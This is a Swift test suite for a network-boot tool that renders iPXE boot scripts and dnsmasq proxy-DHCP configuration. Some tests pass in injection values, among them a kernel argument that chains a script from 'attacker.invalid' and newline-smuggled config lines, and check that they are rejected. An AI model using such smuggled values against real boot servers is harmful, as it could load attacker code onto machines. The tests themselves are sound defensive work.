import Foundation
import Testing
@testable import PXECore

@Suite("iPXE script rendering")
struct IPXERendererTests {
    private let endpoint: HTTPServerEndpoint

    init() throws {
        endpoint = try HTTPServerEndpoint(address: IPv4Address("192.168.50.10"), port: 8080)
    }

    @Test("Menu scripts contain deterministic chain targets and a local fallback")
    func menuScript() throws {
        let entries = [
            try IPXEMenuEntry(
                id: "ubuntu",
                title: "Ubuntu 26.04",
                subtitle: "UEFI and BIOS",
                scriptPath: ManagedRelativePath("boot/image/ubuntu.ipxe")
            ),
            try IPXEMenuEntry(
                id: "windows-11",
                title: "Windows 11",
                scriptPath: ManagedRelativePath("boot/image/windows-11.ipxe")
            ),
        ]

        let script = try IPXEScriptRenderer.renderMenu(
            endpoint: endpoint,
            entries: entries,
            defaultEntryID: "ubuntu"
        )
        #expect(script.hasPrefix("#!ipxe\n"))
        #expect(script.contains("choose --timeout 8000 --default ubuntu"))
        #expect(script.contains("chain http://192.168.50.10:8080/boot/image/ubuntu.ipxe"))
        #expect(script.contains(":local\nexit 0"))
    }

    @Test("Linux paths are encoded and arguments cannot inject commands")
    func linuxScript() throws {
        let entry = try IPXEBootEntry(
            id: "ubuntu",
            title: "Ubuntu",
            payload: .linux(
                kernel: try ManagedRelativePath("assets/image one/vmlinuz"),
                initrds: [try ManagedRelativePath("assets/image one/initrd")],
                arguments: ["ip=dhcp", "boot=casper"]
            )
        )
        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        #expect(script.contains("image%20one/vmlinuz"))
        #expect(script.contains("initrd=initrd ip=dhcp boot=casper"))

        do {
            _ = try IPXEBootEntry(
                id: "bad\nshell",
                title: "Unsafe",
                payload: .chain(script: ManagedRelativePath("boot/menu.ipxe"))
            )
            Issue.record("Injected labels should be rejected")
        } catch {
            #expect(error is IPXERenderError)
        }
    }

    @Test("Secure Boot Linux installs the distribution shim after loading exact payloads")
    func secureBootLinuxScript() throws {
        let entry = try IPXEBootEntry(
            id: "ubuntu-secure",
            title: "Ubuntu 24.04.4 Secure Boot",
            payload: .secureBootLinux(
                kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                shim: try ManagedRelativePath("assets/ubuntu/EFI/boot/bootx64.efi"),
                arguments: ["ip=dhcp", "boot=casper"]
            )
        )

        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        let kernel = try #require(script.range(of: "kernel http://192.168.50.10:8080/assets/ubuntu/casper/vmlinuz"))
        let initrd = try #require(script.range(of: "initrd --name initrd http://192.168.50.10:8080/assets/ubuntu/casper/initrd"))
        let shim = try #require(script.range(of: "shim http://192.168.50.10:8080/assets/ubuntu/EFI/boot/bootx64.efi"))
        let boot = try #require(script.range(of: "boot || goto failed"))
        #expect(kernel.lowerBound < initrd.lowerBound)
        #expect(initrd.lowerBound < shim.lowerBound)
        #expect(shim.lowerBound < boot.lowerBound)
    }

    @Test("Linux arguments reject iPXE control-flow tokens")
    func linuxArgumentInjection() throws {
        for argument in [
            "x ; chain http://attacker.invalid/evil.ipxe ; y",
            ";",
            "&&",
            "||",
            "#comment",
            "console=ttyS0\tchain",
            "console=écran",
        ] {
            let payloads: [IPXEBootPayload] = [
                .linux(
                    kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                    initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                    arguments: [argument]
                ),
                .secureBootLinux(
                    kernel: try ManagedRelativePath("assets/ubuntu/casper/vmlinuz"),
                    initrds: [try ManagedRelativePath("assets/ubuntu/casper/initrd")],
                    shim: try ManagedRelativePath("assets/ubuntu/EFI/boot/bootx64.efi"),
                    arguments: [argument]
                ),
            ]
            for payload in payloads {
                let entry = try IPXEBootEntry(
                    id: "unsafe-argument",
                    title: "Unsafe argument",
                    payload: payload
                )
                #expect(throws: IPXERenderError.self) {
                    try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
                }
            }
        }
    }

    @Test("Display text is quoted and line-based script injection is rejected")
    func escaping() throws {
        let entry = try IPXEMenuEntry(
            id: "quoted",
            title: "Ubuntu \"rescue\" || shell",
            scriptPath: ManagedRelativePath("boot/image/rescue.ipxe")
        )
        let script = try IPXEScriptRenderer.renderMenu(endpoint: endpoint, entries: [entry])
        #expect(script.contains(#"item quoted "Ubuntu \"rescue\" || shell""#))

        do {
            _ = try IPXEMenuEntry(
                id: "unsafe",
                title: "Ubuntu\nshell",
                scriptPath: ManagedRelativePath("boot/image/rescue.ipxe")
            )
            Issue.record("Newline injection should be rejected")
        } catch {
            #expect(error is IPXERenderError)
        }
    }

    @Test("wimboot files receive explicit destination names")
    func windowsScript() throws {
        let files = [
            try WIMBootFile(source: ManagedRelativePath("assets/win/bootmgr"), destinationName: "bootmgr"),
            try WIMBootFile(source: ManagedRelativePath("assets/win/boot/bcd"), destinationName: "BCD"),
            try WIMBootFile(source: ManagedRelativePath("assets/win/sources/boot.wim"), destinationName: "boot.wim"),
        ]
        let entry = try IPXEBootEntry(
            id: "windows",
            title: "Windows",
            payload: .windows(wimboot: ManagedRelativePath("boot/wimboot"), files: files)
        )
        let script = try IPXEScriptRenderer.renderBootScript(endpoint: endpoint, entry: entry)
        #expect(script.contains("kernel http://192.168.50.10:8080/boot/wimboot"))
        #expect(script.contains("initrd --name boot.wim http://192.168.50.10:8080/assets/win/sources/boot.wim boot.wim"))
    }
}

@Suite("dnsmasq proxy configuration")
struct DNSMasqRendererTests {
    @Test("Renderer is proxy-only, firmware-aware, and breaks iPXE loops")
    func rendersSafeProxyConfiguration() throws {
        let configuration = try DNSMasqProxyConfiguration(
            interfaceName: "en8",
            subnet: IPv4Subnet(cidr: "192.168.50.0/24"),
            serverAddress: IPv4Address("192.168.50.10"),
            tftpRootPath: "/Library/Application Support/PXE Studio/tftp",
            biosBootstrap: ManagedRelativePath("undionly.kpxe"),
            uefiBootstrap: ManagedRelativePath("snponly-shim.efi"),
            uefiFallbackBootstrap: ManagedRelativePath("ipxe-shim.efi"),
            menuScript: ManagedRelativePath("boot/menu.ipxe")
        )
        let rendered = DNSMasqConfigRenderer.render(configuration)

        #expect(rendered.contains("port=0"))
        #expect(rendered.contains("dhcp-range=192.168.50.0,proxy,255.255.255.0"))
        #expect(rendered.contains("dhcp-match=set:ipxe,175"))
        #expect(rendered.contains("option:client-arch,0"))
        #expect(rendered.contains("option:client-arch,7"))
        #expect(rendered.contains("option:client-arch,9"))
        #expect(rendered.contains("dhcp-boot=tag:ipxe,http://192.168.50.10:8080/boot/menu.ipxe"))
        #expect(rendered.contains("user=_pxestudio"))
        #expect(rendered.contains("group=_pxestudio"))
        #expect(!rendered.contains("tftp-secure"))
        #expect(!rendered.contains("dhcp-authoritative"))
    }

    @Test("Renderer configuration rejects interface injection and off-subnet servers")
    func rejectsUnsafeConfiguration() throws {
        let subnet = try IPv4Subnet(cidr: "10.0.0.0/24")
        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0\ninterface=en1",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Injected interface should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }

        #expect(throws: DNSMasqConfigurationError.self) {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe"),
                serviceUserName: "root",
                serviceGroupName: "wheel"
            )
        }

        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.1.10"),
                tftpRootPath: "/tmp/tftp",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Off-subnet server should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }

        do {
            _ = try DNSMasqProxyConfiguration(
                interfaceName: "en0",
                subnet: subnet,
                serverAddress: IPv4Address("10.0.0.10"),
                tftpRootPath: "/tmp/tftp\nlog-facility=/tmp/stolen",
                biosBootstrap: ManagedRelativePath("undionly.kpxe"),
                uefiBootstrap: ManagedRelativePath("snponly.efi"),
                menuScript: ManagedRelativePath("boot/menu.ipxe")
            )
            Issue.record("Injected configuration lines should be rejected")
        } catch {
            #expect(error is DNSMasqConfigurationError)
        }
    }
}
